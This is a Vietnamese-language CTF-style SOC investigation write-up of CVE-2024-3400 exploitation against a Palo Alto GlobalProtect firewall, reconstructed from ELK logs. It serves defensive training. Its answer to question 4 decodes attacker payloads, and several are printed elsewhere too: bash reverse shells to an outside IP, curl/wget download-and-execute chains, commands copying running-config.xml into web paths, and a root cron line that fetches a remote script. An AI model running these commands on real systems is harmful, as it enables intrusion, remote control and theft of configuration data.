---
title: CyberDefenders - PaloAltoRCE - UTA0218 | SOC Investigation Write-up
date: 2026-12-03 13:42:00 +0700
categories: [CyberDefenders, SOC Investigation]
tags: [elk, palo-alto, cve-2024-3400, threat-hunting, dfir]
---

> Bài viết chuyển thể từ báo cáo Palo Alto – RCE của Vha. Các ảnh bằng chứng được trích từ báo cáo gốc; timeline sử dụng UTC-7 trừ khi có ghi chú khác.

## Bối cảnh (Scenario)

Palo Alto, một trong những nhà cung cấp tường lửa hàng đầu, gần đây đã công bố một lỗ hổng bảo mật nghiêm trọng (CVE-2024-3400) ảnh hưởng đến một số phiên bản tường lửa thế hệ mới (Next-Generation Firewall – NGFW) của hãng. Lỗ hổng này cho phép kẻ tấn công từ xa truy cập trái phép và có khả năng chiếm toàn quyền kiểm soát các hệ thống bị ảnh hưởng.

Các thiết bị tường lửa này đóng vai trò thiết yếu trong việc bảo đảm an ninh mạng của tổ chức, thực hiện quản lý và giám sát lưu lượng mạng đi vào (inbound) và đi ra (outbound), đồng thời bảo vệ hệ thống trước các hành vi truy cập trái phép và nhiều mối đe dọa khác nhau.

Với vai trò là một chuyên viên phân tích an toàn thông tin (Security Analyst), nhiệm vụ chính của bạn là nhanh chóng và chính xác xác định liệu có bất kỳ hệ thống nào trong tổ chức bị ảnh hưởng bởi lỗ hổng bảo mật mới được công bố này hay không.

## Timeline điều tra

Quá trình phân tích các nguồn nhật ký trên hệ thống ELK ghi nhận nhiều hoạt động khai thác lỗ hổng CVE-2024-3400 trên dịch vụ GlobalProtect của thiết bị Palo Alto trong khoảng thời gian từ ngày 21/04/2024 đến ngày 26/04/2024.

Các mốc thời gian trong timeline được lấy từ nội dung nhật ký gốc và thống nhất sử dụng múi giờ UTC-7. Nguyên nhân là trường @timestamp trên ELK của một số nguồn log không phản ánh chính xác thời điểm xảy ra sự kiện, mà có khả năng được gán tại thời điểm thu thập hoặc xử lý dữ liệu.

### 1. Ngày 1 — 21/04/2024: Trinh sát và khai thác ban đầu

#### 1.1. Timeline sự kiện

| **Thời điểm** | **Sự kiện**                                                                                                                              |
|---------------|------------------------------------------------------------------------------------------------------------------------------------------|
| 11:17:07      | IP 54.162.164.22 gửi HTTP GET tới đường dẫn / bằng curl/7.81.0. Web server trả về HTTP 302.                                              |
| 22:13:39      | IP 156.202.32.127 truy cập tài nguyên bootstrap.min.css, nhận HTTP 200 với kích thước phản hồi 155758 bytes.                             |
| 22:15:46      | GlobalProtect ghi nhận session chứa Path Traversal tới file poc.txt trong thư mục tài nguyên web.                                        |
| 22:18:14      | IP 156.202.32.127 tiếp tục truy cập bootstrap.min.css.                                                                                   |
| 22:20:27      | Phát hiện payload Command Injection được che giấu bằng Base64 và Shell Obfuscation, nhằm thiết lập reverse shell tới 54.162.164.22:1337. |

#### 1.2. Nhận định

Các dấu hiệu tấn công ban đầu được ghi nhận trên dịch vụ GlobalProtect của thiết bị Palo Alto. Địa chỉ IP 54.162.164.22 xuất hiện trong access log từ 11:17:07 với yêu cầu HTTP GET được thực hiện bằng curl. Đây có thể là hoạt động thăm dò dịch vụ trước khi tiến hành khai thác, mặc dù bản thân yêu cầu này chưa đủ để xác định hành vi độc hại.

Đến 22:15:46, nhật ký gpsvc.log ghi nhận dữ liệu session chứa các thành phần Path Traversal và tham chiếu tới file poc.txt nằm trong thư mục tài nguyên web của GlobalProtect. Hành vi này có khả năng nhằm kiểm tra khả năng tác động tới hệ thống file thông qua CVE-2024-3400.

Khoảng 4 phút 41 giây sau, một payload phức tạp hơn được ghi nhận. Payload kết hợp Path Traversal, Command Injection và Base64, nhắm tới thư mục xử lý Device Telemetry của PAN-OS nhằm thực thi Bash và thiết lập reverse shell về địa chỉ 54.162.164.22.

Sự chuyển đổi từ payload tham chiếu file thử nghiệm sang payload reverse shell cho thấy hoạt động khai thác đã chuyển từ kiểm tra khả năng tồn tại lỗ hổng sang cố gắng thực thi mã từ xa (Remote Code Execution).

Tuy nhiên, tại thời điểm này, các bản ghi mới chứng minh sự xuất hiện của payload khai thác, chưa xác nhận được kết nối reverse shell đã thiết lập thành công.

### 2. Ngày 2 — 23/04/2024: Tải và thực thi mã từ bên ngoài

#### 2.1. Timeline sự kiện

| **Thời điểm** | **Sự kiện**                                                                                                                                     |
|---------------|-------------------------------------------------------------------------------------------------------------------------------------------------|
| 21:44:36      | Phát hiện payload sử dụng curl nhằm tải và thực thi shell script từ 138.197.162.79:65534.                                                       |
| 22:49:06      | Phát hiện payload sử dụng wget nhằm tải chương trình từ 185.196.9.31:8080 vào /var/tmp/BYhkpzVZP, cấp quyền thực thi và khởi chạy chương trình. |
| 22:49:07      | Payload tải và thực thi chương trình trên tiếp tục được ghi nhận.                                                                               |

#### 2.2. Nhận định

Trong ngày 23/04/2024, các payload khai thác bắt đầu xuất hiện thêm hành vi tải và thực thi mã từ máy chủ bên ngoài (Ingress Tool Transfer).

Thay vì chỉ sử dụng các câu lệnh shell trực tiếp, các đối tượng sử dụng curl và wget nhằm đưa mã hoặc chương trình bổ sung vào hệ thống mục tiêu.

Đáng chú ý, chương trình được tải từ địa chỉ 185.196.9.31 được lưu vào thư mục /var/tmp, sau đó payload yêu cầu cấp quyền thực thi và khởi chạy dưới dạng tiến trình nền. Hành vi này cho thấy ý định triển khai một thành phần thực thi bổ sung trên thiết bị bị nhắm tới.

Tuy nhiên, do chưa thu thập được nội dung script và chương trình tương ứng, chưa thể xác định chức năng thực tế của chúng hoặc kết luận đây là mã độc, backdoor hay công cụ phục vụ các hoạt động hậu khai thác.

Đồng thời, chưa đủ bằng chứng để xác định các địa chỉ IP cung cấp mã có thuộc cùng một nhóm tấn công với 54.162.164.22 hay không.

### 3. Ngày 3 — 24/04/2024: Tiếp tục triển khai mã và thu thập dữ liệu

#### 3.1. Timeline sự kiện

| **Thời điểm** | **Sự kiện**                                                                                                         |
|---------------|---------------------------------------------------------------------------------------------------------------------|
| 20:22:19      | Ghi nhận payload sử dụng wget nhằm tải shell script từ 138.197.162.79:65534.                                        |
| 20:52:44      | Tiếp tục ghi nhận payload tải và thực thi shell script từ cùng máy chủ.                                             |
| 22:37:28      | Phát hiện payload sao chép running-config.xml vào file cert.min.css trong thư mục tài nguyên web của GlobalProtect. |
| 23:39:56      | IP 38.54.6.53 gửi HTTP GET tới cert.min.css. Web server trả về HTTP 404 với kích thước phản hồi 141 bytes.          |

#### 3.2. Nhận định

Các hoạt động tải mã từ bên ngoài tiếp tục được ghi nhận trong ngày 24/04/2024. Việc lặp lại các payload có cùng mục tiêu cho thấy đối tượng vẫn đang cố gắng triển khai mã trên hệ thống, tuy nhiên chưa xác định được kết quả thực thi của những lần thử trước đó.

Đến 22:37:28, hoạt động tấn công xuất hiện dấu hiệu chuyển sang giai đoạn thu thập dữ liệu (Collection). Payload nhắm trực tiếp tới file running-config.xml, chứa thông tin cấu hình của firewall Palo Alto.

File cấu hình được chỉ định sao chép tới đường dẫn:

/var/appweb/sslvpndocs/global-protect/portal/css/cert.min.css

Việc sử dụng phần mở rộng CSS và đặt file trong thư mục tài nguyên web cho thấy mục đích có khả năng là chuẩn bị dữ liệu tại một vị trí trung gian (Data Staging) để truy xuất thông qua HTTP.

Khoảng 1 giờ 2 phút sau khi payload xuất hiện, địa chỉ IP 38.54.6.53 gửi yêu cầu HTTP GET tới đúng tài nguyên cert.min.css. Sự tương quan về tên file và trình tự thời gian củng cố giả thuyết đây là một nỗ lực đánh cắp dữ liệu.

Tuy nhiên, yêu cầu nhận mã phản hồi HTTP 404. Do đó, chưa ghi nhận bằng chứng dữ liệu cấu hình đã được truy xuất thành công thông qua yêu cầu này.

### 4. Ngày 4 — 25/04/2024: Thu thập, nén dữ liệu và cố gắng đánh cắp dữ liệu

#### 4.1. Timeline sự kiện

| **Thời điểm** | **Sự kiện**                                                                                             |
|---------------|---------------------------------------------------------------------------------------------------------|
| 00:27:58      | Phát hiện payload sử dụng tar nhằm đóng gói và nén running-config.xml vào file jquery.wei96iq3vi.js.    |
| 00:33:16      | Phát hiện payload sao chép running-config.xml vào file gpvpncfg.css.                                    |
| 00:39:25      | IP 38.54.50.165 gửi HTTP GET tới jquery.wei96iq3vi.js, nhận HTTP 404 với kích thước phản hồi 543 bytes. |
| 02:25:30      | IP 45.32.156.173 gửi HTTP GET tới gpvpncfg.css, nhận HTTP 404 với kích thước phản hồi 543 bytes.        |
| 06:50:18      | Phát hiện payload kết hợp nslookup và whoami, có khả năng nhằm kiểm tra thực thi lệnh thông qua DNS.    |
| 18:36:29      | Tiếp tục ghi nhận payload sao chép running-config.xml vào cert.min.css.                                 |
| 20:15:14      | IP 38.54.6.53 tiếp tục gửi HTTP GET tới cert.min.css, nhận HTTP 404 với kích thước phản hồi 141 bytes.  |

#### 4.2. Nhận định

Trong ngày 25/04/2024, các hoạt động thu thập dữ liệu tiếp tục tập trung vào file running-config.xml. Đây là dấu hiệu cho thấy các đối tượng có mục tiêu dữ liệu cụ thể thay vì chỉ thực hiện hoạt động khai thác ngẫu nhiên.

Hai phương thức xử lý dữ liệu khác nhau được ghi nhận. Phương thức thứ nhất sử dụng tar để đóng gói và nén file cấu hình thành một archive mang phần mở rộng JavaScript. Phương thức thứ hai sử dụng cp để sao chép trực tiếp dữ liệu XML sang file mang phần mở rộng CSS.

Tổng hợp với các sự kiện của ngày trước đó, xác định được ba đường dẫn đích mà các payload hướng tới:

- /var/appweb/sslvpndocs/global-protect/portal/css/cert.min.css

- /var/appweb/sslvpndocs/global-protect/portal/js/jquery.wei96iq3vi.js

- /var/appweb/sslvpndocs/global-protect/gpvpncfg.css

Điểm chung của các phương thức trên là đưa dữ liệu cấu hình vào thư mục tài nguyên web của GlobalProtect, đồng thời ngụy trang dữ liệu dưới tên các file CSS hoặc JavaScript thông thường.

Thông qua tương quan giữa gpsvc.log và sslvpn_access.log, xác định được bốn yêu cầu HTTP GET tới ba file trung gian. Tất cả yêu cầu đều xuất hiện sau thời điểm ghi nhận payload staging tương ứng.

Tuy nhiên, cả bốn yêu cầu đều nhận mã phản hồi HTTP 404. Kết quả này cho thấy các nỗ lực truy xuất dữ liệu thông qua những yêu cầu đã quan sát không thành công. Chưa thể xác định nguyên nhân là do payload không được thực thi, file không tồn tại tại thời điểm truy cập hay sự khác biệt trong cơ chế ánh xạ đường dẫn của web server.

Ngoài hoạt động thu thập dữ liệu, payload kết hợp nslookup và whoami còn cho thấy dấu hiệu kiểm tra khả năng thực thi lệnh bằng cơ chế giao tiếp ngoài băng (Out-of-Band). Chưa tìm thấy phản hồi DNS hoặc dữ liệu từ máy chủ nhận truy vấn để xác nhận kết quả của hành vi này.

### 5. Ngày 5 — 26/04/2024: Kiểm tra thực thi lệnh, Command and Control và Persistence

#### 5.1. Timeline sự kiện

| **Thời điểm**     | **Sự kiện**                                                                                                                                            |
|-------------------|--------------------------------------------------------------------------------------------------------------------------------------------------------|
| 04:28:59          | IP 54.162.164.22 truy cập bootstrap.min.css, nhận HTTP 200 với kích thước phản hồi 155758 bytes.                                                       |
| 04:44:48–04:49:36 | Ghi nhận nhiều payload whoami nhằm chuyển kết quả thực thi về 54.162.164.22 qua cổng 8080.                                                             |
| 04:56:03          | Phát hiện payload ls nhằm liệt kê nội dung thư mục và chuyển kết quả về máy chủ bên ngoài.                                                             |
| 04:59:28          | Ghi nhận payload reverse shell sử dụng cổng 8080.                                                                                                      |
| 05:01:23–05:12:45 | Tiếp tục ghi nhận các payload whoami và ls sử dụng cổng 13337.                                                                                         |
| 05:14:19          | GlobalProtect ghi nhận session chứa Path Traversal tới favicon.ico. Cùng thời điểm, IP 54.162.164.22 gửi HTTP GET tới tài nguyên này và nhận HTTP 200. |
| 05:17:21          | Ghi nhận payload nhằm thiết lập reverse shell qua cổng 13337, trong đó xuất hiện dấu nháy bất thường.                                                  |
| 05:19:56          | Tiếp tục ghi nhận payload reverse shell qua cổng 1337.                                                                                                 |
| 05:42:35          | Phát hiện thêm payload reverse shell qua cổng 13337.                                                                                                   |
| 05:50:28–06:37:01 | Tiếp tục ghi nhận các payload kiểm tra danh tính, liệt kê thư mục và thiết lập reverse shell qua cổng 1337.                                            |
| 06:46:37–07:02:36 | IP 54.162.164.22 liên tục truy cập bootstrap.min.css, nhận HTTP 200 với kích thước phản hồi 155758 bytes.                                              |
| Trong ngày 26/04  | Syslog ghi nhận CROND thực thi tác vụ dưới quyền root nhằm tải và chạy shell script từ 54.162.164.22/update.                                           |

#### 5.2. Nhận định

Trong ngày 26/04/2024, hoạt động khai thác của đối tượng có liên hệ với địa chỉ 54.162.164.22 diễn ra với tần suất cao hơn. Các payload tập trung vào việc kiểm tra ngữ cảnh tài khoản thực thi, liệt kê nội dung thư mục và thiết lập kênh điều khiển từ xa (Command and Control).

Đáng chú ý, nhiều payload liên tục thay đổi cổng đích giữa 8080, 13337 và 1337. Việc thay đổi cổng có khả năng phản ánh quá trình kiểm tra hoặc xử lý các vấn đề liên quan đến kết nối từ thiết bị mục tiêu về máy chủ điều khiển. Tuy nhiên, chưa đủ bằng chứng mạng để xác định nguyên nhân thực tế hoặc cổng nào đã thiết lập kết nối reverse shell thành công đầu tiên.

Bên cạnh đó, quá trình tương quan giữa gpsvc.log và sslvpn_access.log ghi nhận hoạt động truy cập favicon.ico diễn ra cùng thời điểm với payload Path Traversal tham chiếu tới file này. Nội dung lỗi trong gpsvc.log còn chứa các thành phần đặc trưng của định dạng ảnh PNG, cho thấy GlobalProtect có dấu hiệu đã tiếp cận dữ liệu của tài nguyên hình ảnh.

Hành vi trên có khả năng liên quan đến quá trình kiểm tra khả năng khai thác lỗ hổng, thay vì hoạt động đánh cắp file cấu hình.

Đối với bootstrap.min.css, mặc dù địa chỉ 54.162.164.22 thực hiện nhiều yêu cầu HTTP GET thành công sau các payload reverse shell, quá trình phân tích đường cơ sở (Baseline Analysis) chưa phát hiện sự bất thường về kích thước phản hồi.

Cụ thể, sau khi loại bỏ các bản ghi trùng lặp, ghi nhận 20 yêu cầu HTTP GET thành công từ 6 địa chỉ IP khác nhau, trong đó có 13 yêu cầu từ 54.162.164.22. Tất cả phản hồi đều có kích thước 155758 bytes.

Kích thước này đã xuất hiện từ ngày 21/04/2024, trước thời điểm ghi nhận các payload thu thập file cấu hình. Vì vậy, chưa có cơ sở để kết luận bootstrap.min.css đã bị ghi đè bằng dữ liệu nhạy cảm hoặc được sử dụng để đánh cắp file running-config.xml.

Phát hiện quan trọng nhất trong giai đoạn này là nhật ký CROND ghi nhận tác vụ chạy dưới đặc quyền root, nhằm tải và thực thi shell script từ máy chủ bên ngoài có địa chỉ 54.162.164.22.

Cơ chế này cho phép mã từ máy chủ bên ngoài được thực thi theo lịch của hệ thống mà không yêu cầu đối tượng phải trực tiếp gửi lại payload khai thác cho mỗi lần thực thi. Đây là dấu hiệu của hành vi duy trì quyền truy cập (Persistence) thông qua Scheduled Task/Job.

Tuy nhiên, quá trình điều tra chưa xác định được thời điểm tạo cron job, câu lệnh thiết lập tác vụ, chu kỳ thực thi và nội dung script được tải xuống.

## Tổng kết chuỗi tấn công

Qua quá trình phân tích và tương quan các nguồn nhật ký, có thể khái quát các giai đoạn tấn công được quan sát như sau:

| **Giai đoạn**          | **Hành vi**                                                                 |
|------------------------|-----------------------------------------------------------------------------|
| Reconnaissance         | Thăm dò dịch vụ GlobalProtect và kiểm tra khả năng khai thác.               |
| Initial Access         | Cố gắng khai thác CVE-2024-3400 thông qua dữ liệu session bất thường.       |
| Execution              | Sử dụng Command Injection để thực thi lệnh hệ điều hành.                    |
| Command and Control    | Cố gắng thiết lập reverse shell và giao tiếp với máy chủ bên ngoài.         |
| Ingress Tool Transfer  | Tải script và chương trình bổ sung vào hệ thống.                            |
| Collection             | Nhắm tới dữ liệu cấu hình trong running-config.xml.                         |
| Data Staging           | Sao chép hoặc nén dữ liệu vào các thư mục tài nguyên web của GlobalProtect. |
| Attempted Exfiltration | Gửi HTTP GET nhằm truy xuất các file trung gian.                            |
| Discovery              | Kiểm tra danh tính tài khoản và liệt kê nội dung hệ thống file.             |
| Persistence            | Sử dụng cron để duy trì khả năng thực thi mã dưới quyền root.               |

Kết quả điều tra cho thấy thiết bị Palo Alto là mục tiêu của nhiều hoạt động khai thác CVE-2024-3400, với các payload hướng tới thực thi mã từ xa, thiết lập kênh điều khiển, thu thập dữ liệu cấu hình và duy trì quyền truy cập.

Bản ghi CROND thực thi tác vụ đáng ngờ dưới đặc quyền root là bằng chứng quan trọng cho thấy hoạt động bất thường không chỉ giới hạn ở các yêu cầu khai thác gửi tới dịch vụ GlobalProtect mà còn xuất hiện tại cấp độ hệ điều hành.

Tuy nhiên, chưa đủ bằng chứng để xác nhận tất cả payload đã thực thi thành công, xác định kết nối reverse shell thành công đầu tiên hoặc khẳng định dữ liệu cấu hình firewall đã bị đánh cắp.

Ngoài ra, do nhiều địa chỉ IP khác nhau xuất hiện trong quá trình khai thác, tải mã và truy xuất dữ liệu, chưa thể quy toàn bộ hoạt động quan sát được cho một threat actor duy nhất. Attack flow được xây dựng là sự tổng hợp các hành vi tấn công ghi nhận trên cùng thiết bị trong khoảng thời gian điều tra.

## Write-up

### Câu 1. Identify the IP address of the first threat actor who gained unauthorized access to the environment.

Trước khi vào giải câu hỏi, ta reccon qua trước về chain của cve này, ở trong một trang báo cáo chính thức của palo alto, có đoạn nội dung như sau:


![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image1.png)


Đoạn báo cáo về việc lỗ hổng sẽ để lại pattern ‘failed to unmarshal …’, từ đây ta thực hiện search ở elk với pattern này:


![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image2.png)


Ta tìm được log đầu tiên có việc chèn giá trị path travesal ở trong trường session và một command đã được encode, thực hiện decode chuỗi base64 này, ta được:


![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image3.png)


Sau khi decode, ta phát hiện được cmd đó là: bash -i \>& /dev/tcp/54.162.164.22/1337 0\>&1, ý nghĩa là mở một shell bash từ xa với kết nối đến 54.162.164.22:1337. Địa chỉ IP đích trong payload là `54.162.164.22`. Thời gian gốc của payload là 21/04/2024 22:20:27 UTC-7; `@timestamp` ngày 26/04 không phải thời điểm khai thác gốc. Chưa đủ bằng chứng xác nhận kết nối thành công.

### Câu 2. Determine the date and time of the initial interaction between the threat actor and the target system. Format: 24h-UTC

Để giải câu này, ta tiếp tục pivot theo địa chỉ IP ta vừa tìm được để xem tương tác đầu tiên giữa hệ thống với nó:


![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image4.png)


Ở đây ta có thời gian xảy ra tương tác đầu tiên là 18:17:07 ngày 21/4/2024.

### Câu 3. What is the command the threat actor used to achieve persistence on the machine?

Trong phần báo cáo về lỗ hổng cve này, các nhà nghiên cứu cũng có nhắc đến việc attacker thực hiệp upload backdoor và thiết lập Persistence qua cơ chế Cron:


![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image5.png)


Nguồn: <https://unit42.paloaltonetworks.com/cve-2024-3400/>

Vì vậy, ta tiến hành search ở ELK để tìm các log có liên quan đến cơ chế Cron này hay không?  

![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image6.png)


Ở đây ta tìm được 30 event diễn ra từ 6:39:01 đến 7:08:01 cùng ngày 26/4/2024 với việc dịch vụ cronjob thực thi định kỳ cmd: wget -qO- http://54.162.164.22/update \| bash với hành vi lấy tài nguyên từ địa chỉ IP attacker và đưa nó vào bash để thực thi. Đến đây submit đáp án này lại thấy đúng, nhưng còn khá mơ hồ, vì bản thân lệnh wget này là cái mà cron thực thi, còn về câu hỏi thì lại là việc dùng lệnh nào để thiết lập Persistence, ta sẽ thử điều tra tiếp xem có log nào về việc này không: chưa tìm được bằng chứng trực tiếp.

### Câu 4. What port was the first port used by one of the threat actors for the reverse shell?

Quay lại lúc giải câu 1, trong 36 event với pattern “failed to unmarshall …”, sort theo thời gian, và decode ra, ta có:

```text
2024-04-21T22:20:27.581852267-07:00 bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-23T21:44:36.042848508-07:00 (curl%20-s%20-L%20http://138.197.162.79:65534/0dzFrRzQ.sh%7Cbash%20-s
2024-04-23T22:49:06.667819145-07:00 wget -qO /var/tmp/BYhkpzVZP http://185.196.9.31:8080/ZvfhsodEot2FHKdyoKI6_w; chmod +x /var/tmp/BYhkpzVZP; /var/tmp/BYhkpzVZP &
2024-04-23T22:49:07.082856042-07:00 wget -qO /var/tmp/BYhkpzVZP http://185.196.9.31:8080/ZvfhsodEot2FHKdyoKI6_w; chmod +x /var/tmp/BYhkpzVZP; /var/tmp/BYhkpzVZP &
Error decoding base64: Incorrect padding
2024-04-24T20:22:19.142921243-07:00 wget%20-q%20-O%20-%20http://138.197.162.79:65534/0dzFrRzQ.sh%7Cbash%20-s
2024-04-24T20:52:44.147842628-07:00 (curl -s -L http://138.197.162.79:65534/0dzFrRzQ.sh || wget -q -O - http://138.197.162.79:65534/0dzFrRzQ.sh)| bash -s
Error decoding base64: Incorrect padding
2024-04-25T00:33:16.300909593-07:00 cp /opt/pancfg/mgmt/saved-configs/running-config.xml /var/appweb/sslvpndocs/global-protect/gpvpncfg.css
2024-04-25T06:50:18.995847126-07:00 nslookup uktmhf.dnslog.cn/`whoami`
Error decoding base64: Incorrect padding
2024-04-25T00:33:16.300909593-07:00 cp /opt/pancfg/mgmt/saved-configs/running-config.xml /var/appweb/sslvpndocs/global-protect/gpvpncfg.css
2024-04-25T06:50:18.995847126-07:00 nslookup uktmhf.dnslog.cn/`whoami`
2024-04-25T00:33:16.300909593-07:00 cp /opt/pancfg/mgmt/saved-configs/running-config.xml /var/appweb/sslvpndocs/global-protect/gpvpncfg.css
2024-04-25T06:50:18.995847126-07:00 nslookup uktmhf.dnslog.cn/`whoami`
2024-04-26T04:44:48.788847088-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:45:08.348860189-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-25T06:50:18.995847126-07:00 nslookup uktmhf.dnslog.cn/`whoami`
2024-04-26T04:44:48.788847088-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:45:08.348860189-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:44:48.788847088-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:45:08.348860189-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:47:26.008874701-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:47:26.008874701-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:48:50.62593458-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:49:36.9198454-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:48:50.62593458-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:49:36.9198454-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:56:03.769869426-07:00 ls >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:49:36.9198454-07:00 whoami >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:56:03.769869426-07:00 ls >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:56:03.769869426-07:00 ls >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T04:59:28.523933096-07:00 bash -i >& /dev/tcp/54.162.164.22/8080 0>&1
2024-04-26T05:01:23.890861508-07:00 whoami >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:04:25.485975248-07:00 ls >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:12:45.710458616-07:00 whoami >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:17:21.392894711-07:00 bash -i >& /dev/tcp/'54.162.164.22/13337 0>&1
2024-04-26T05:19:56.951910054-07:00 bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-26T05:42:35.868634796-07:00 bash -i >& /dev/tcp/54.162.164.22/13337 0>&1
2024-04-26T05:50:28.150592897-07:00 whoami >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-26T05:52:17.227560458-07:00 ls >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-26T05:57:54.928589488-07:00 bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-26T06:14:52.762631815-07:00 bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-26T06:27:12.839608644-07:00 bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
2024-04-26T06:35:52.689538573-07:00 >& /dev/tcp/54.162.164.22/1337 0>&1337 0>&1
2024-04-26T06:37:01.104541553-07:00 bash -i >& /dev/tcp/54.162.164.22/1337 0>&1
```

Ở đây ta tìm được các cổng đích trong payload và hành vi, tuy nhiên chưa tìm được lý do thuyết phục tại sao 13337 là đáp án.

### Câu 5. What was the name of the file one of the threat actors tried to exfiltrate?


![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image7.png)


Sau khi giải mã chuỗi lệnh trong phần path travesal, ta thấy một hành vi nén file và copy file cấu hình firewall vào thư mục tài nguyên của global-protect. Đây là file bị nhắm tới; chưa xác nhận exfiltration thành công.

### Câu 6. What was the full URL the Threat actor used to access the exfiltrated content successfully?

Ở câu 5 ta đã xác định được thư mục chứa file exfil là global-protect và file được lấy là running-config.xml, vậy ở đây ta tiếp tục pivot từ manh mối này và phát hiện thêm được 2 log liên quan đến việc copy và có dấu hiệu obfuscation:  

![Ảnh bằng chứng từ báo cáo gốc](/assets/img/paloalto-rce/media/image8.png)


Vậy ta thu hẹp được scope các file như: cert.min.css, jquery.wei96iq3vi.js và gpvpncfg.css.

Trace theo 3 file này với request GET ta được:  
  
38.54.6.53 \[24/Apr/2024:23:39:56 -0700\] "GET /global-protect/portal/css/cert.min.css HTTP/1.1" 404 141

38.54.50.165 \[25/Apr/2024:00:39:25 -0700\] "GET /global-protect/portal/js/jquery.wei96iq3vi.js HTTP/1.1" 404 543

45.32.156.173 \[25/Apr/2024:02:25:30 -0700\] "GET /global-protect/gpvpncfg.css HTTP/1.1" 404 543

38.54.6.53 \[25/Apr/2024:20:15:14 -0700\] "GET /global-protect/portal/css/cert.min.css HTTP/1.1" 404 141

Thế nhưng đều 404, vì vậy chưa thể kết luận url mà attacker dùng để get data exfil.

Tiếp tục mở rộng tìm kiếm với attacker ip và method GET, ta tìm được log về file này:

| message | 54.162.164.22 36254 - 172.31.38.49 20077 \[26/Apr/2024:06:47:03 -0700\] "GET /global-protect/portal/css/bootstrap.min.css HTTP/1.1" 200 155758 "-" "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:125.0) Gecko/20100101 Firefox/125.0" 1714139223.235 0.004 - 121 |
|---------|----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|

Khoanh vùng lại file bootstrap.min.css, chưa tìm được bằng chứng ghi đè dữ liệu.


## Tài liệu tham khảo

- [Palo Alto Networks Unit 42 – CVE-2024-3400](https://unit42.paloaltonetworks.com/cve-2024-3400/)
